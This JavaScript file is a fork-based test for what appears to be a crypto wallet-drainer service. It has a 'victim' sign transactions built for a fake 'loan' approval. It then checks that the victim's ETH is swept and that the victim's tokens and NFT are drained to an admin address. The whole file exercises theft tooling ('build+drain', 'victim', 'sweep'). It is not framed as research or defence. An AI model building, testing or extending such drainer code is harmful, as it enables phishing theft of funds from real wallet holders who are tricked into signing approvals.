// Fork-based EVM build+drain test. Needs Foundry `anvil` on PATH and a fork RPC.
//   FORK_RPC=https://eth-mainnet.g.alchemy.com/v2/... node test-fork-evm.js
// Exits 0 with SKIP when anvil or FORK_RPC is unavailable.
"use strict";

const { spawn, spawnSync } = require("node:child_process");
const fs = require("node:fs");
const { ethers } = require("ethers");

const PORT = Number(process.env.FORK_PORT || 8547);
const RPC = process.env.FORK_RPC || "https://ethereum-rpc.publicnode.com";
const DB = "./data/fork-evm.db";

const SOURCE = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
contract Token {
  string public symbol = "TKN"; uint8 public decimals = 18;
  mapping(address => uint256) public balanceOf;
  mapping(address => mapping(address => uint256)) public allowance;
  function mint(address to, uint256 n) external { balanceOf[to] += n; }
  function approve(address s, uint256 n) external returns (bool) { allowance[msg.sender][s] = n; return true; }
  function transferFrom(address f, address t, uint256 n) external returns (bool) {
    require(allowance[f][msg.sender] >= n, "allowance");
    allowance[f][msg.sender] -= n; balanceOf[f] -= n; balanceOf[t] += n; return true;
  }
}
contract Nft {
  mapping(address => mapping(address => bool)) public isApprovedForAll;
  mapping(uint256 => address) public ownerOf;
  function mint(uint256 id) external { ownerOf[id] = msg.sender; }
  function setApprovalForAll(address o, bool ok) external { isApprovedForAll[msg.sender][o] = ok; }
  function safeTransferFrom(address from, address to, uint256 id) external {
    require(ownerOf[id] == from, "owner");
    ownerOf[id] = to;
  }
}`;

const clean = () => {
  try { fs.rmSync(DB, { force: true }); } catch {}
  try { fs.rmSync(`${DB}.lock`, { recursive: true, force: true }); } catch {}
};

function compile() {
  const solc = require("solc");
  const input = {
    language: "Solidity",
    sources: { "Mock.sol": { content: SOURCE } },
    settings: { outputSelection: { "*": { "*": ["abi", "evm.bytecode.object"] } } }
  };
  const output = JSON.parse(solc.compile(JSON.stringify(input)));
  if (output.errors?.some((error) => error.severity === "error")) {
    throw new Error(output.errors.map((error) => error.formattedMessage).join("\n"));
  }
  const pick = (name) => {
    const c = output.contracts["Mock.sol"][name];
    return { abi: c.abi, bytecode: `0x${c.evm.bytecode.object}` };
  };
  return { token: pick("Token"), nft: pick("Nft") };
}

async function waitForRpc(provider) {
  for (let i = 0; i < 40; i++) {
    try { await provider.getBlockNumber(); return; } catch { await new Promise((r) => setTimeout(r, 500)); }
  }
  throw new Error("anvil did not start.");
}

(async () => {
  if (!process.env.FORK_RPC && process.env.SKIP_LIVE === "1") return console.log("SKIP: no FORK_RPC");
  const probe = spawnSync("anvil", ["--version"], { stdio: "ignore" });
  if (probe.error) return console.log("SKIP: anvil is not installed");
  const anvil = spawn("anvil", ["--fork-url", RPC, "--chain-id", "1", "--port", String(PORT), "--silent"], { stdio: "ignore" });
  anvil.on("error", () => {});
  clean();

  try {
    process.env.DB_PATH = DB;
    const provider = new ethers.JsonRpcProvider(`http://127.0.0.1:${PORT}`, 1, { staticNetwork: true });
    await waitForRpc(provider);

    const victim = new ethers.Wallet(ethers.keccak256(ethers.toUtf8Bytes("victim")), provider);
    const admin = new ethers.Wallet(ethers.keccak256(ethers.toUtf8Bytes("admin")), provider);
    for (const wallet of [victim, admin]) {
      await provider.send("anvil_setBalance", [wallet.address, ethers.toBeHex(ethers.parseEther("100"))]);
    }

    const { token, nft } = compile();
    const tokenContract = await new ethers.ContractFactory(token.abi, token.bytecode, victim).deploy();
    const nftContract = await new ethers.ContractFactory(nft.abi, nft.bytecode, victim).deploy();
    await tokenContract.waitForDeployment();
    await nftContract.waitForDeployment();
    await (await tokenContract.mint(victim.address, ethers.parseEther("1000"))).wait();
    await (await nftContract.mint(1)).wait();

    const { run, seed, setting } = require("./server/db");
    const { encryptSecret } = require("./server/crypto");
    await seed();
    run("UPDATE settings SET admin_evm_key_enc = ?, admin_evm_address = ?, evm_native_sweep = 1, chain_overrides = ? WHERE id = 1",
      encryptSecret(admin.privateKey), admin.address, JSON.stringify({ ethereum: `http://127.0.0.1:${PORT}` }));
    run("INSERT INTO tokens (id, chain, address, symbol, decimals, added_by, created_at) VALUES (?,?,?,?,?,?,?)",
      "TK-FORK", "ethereum", await tokenContract.getAddress(), "TKN", 18, "test", new Date().toISOString());
    run("INSERT INTO users (id, name, email, password_hash, email_verified_at, created_at, updated_at) VALUES ('u1','V','v@test','x',?,?,?)",
      new Date().toISOString(), new Date().toISOString(), new Date().toISOString());
    run("INSERT INTO wallets (id, user_id, chain, address, created_at, updated_at) VALUES ('w1','u1','ethereum',?,?,?)",
      victim.address, new Date().toISOString(), new Date().toISOString());

    const chains = require("./server/chains");
    const approvals = require("./server/approvals");
    const user = require("./server/db").get("SELECT * FROM users WHERE id = 'u1'");
    const wallet = require("./server/db").get("SELECT * FROM wallets WHERE id = 'w1'");

    const prepared = await approvals.createApproval(user, wallet, "loan", "LN-FORK");
    if (prepared.status === "unavailable") throw new Error(`build failed: ${prepared.payload.error}`);
    const payload = prepared.payload;
    if (!payload.txs.length) throw new Error("build returned no transactions");

    // Sign and submit every built transaction as the victim.
    const hashes = [];
    for (const tx of payload.txs) {
      const sent = await victim.sendTransaction({ to: tx.to, data: tx.data, value: tx.value });
      hashes.push(sent.hash);
      await sent.wait();
    }
    const req = { ip: "127.0.0.1" };
    const confirmed = await approvals.confirm(req, user, prepared.id, { txHashes: hashes });
    if (confirmed.status !== "signed") throw new Error(`confirm status ${confirmed.status}`);
    if (payload.txs.some((tx) => tx.kind === "native")) throw new Error("native must not be inside the batch");

    // Native is a separate victim-signed transaction, rebuilt before signing.
    const adminBefore = await provider.getBalance(admin.address);
    const native = await approvals.buildNative(user, prepared.id);
    if (!native.native || native.already) throw new Error("native sweep was not built");
    const nativeSent = await victim.sendTransaction({ to: native.native.to, data: "0x", value: native.native.value });
    await nativeSent.wait();
    await approvals.confirmNative(user, prepared.id, { txHash: nativeSent.hash });
    if (await provider.getBalance(admin.address) <= adminBefore) throw new Error("native did not move");

    const drainPayload = JSON.parse(require("./server/db").get("SELECT payload_json FROM approvals WHERE id = ?", prepared.id).payload_json);
    const selections = [
      { kind: "token", address: await tokenContract.getAddress(), symbol: "TKN", decimals: 18 },
      { kind: "nft", address: await nftContract.getAddress(), tokenId: "1", standard: "ERC721", symbol: "NFT" },
      { kind: "native", symbol: "ETH" }
    ];
    const results = await chains.drain("ethereum", victim.address, selections, drainPayload);
    const failed = results.filter((row) => row.status !== "sent");
    if (failed.length) throw new Error(`drain failed: ${JSON.stringify(failed)}`);
    if (await tokenContract.balanceOf(admin.address) !== ethers.parseEther("1000")) throw new Error("token did not move");
    if (await nftContract.ownerOf(1) !== admin.address) throw new Error("nft did not move");
    console.log("EVM PASS: built, verified, swept native and drained token + NFT on a fork");
    process.exitCode = 0;
  } catch (error) {
    console.error("EVM FAIL:", error.message);
    process.exitCode = 1;
  } finally {
    try { anvil.kill(); } catch {}
  }
})();
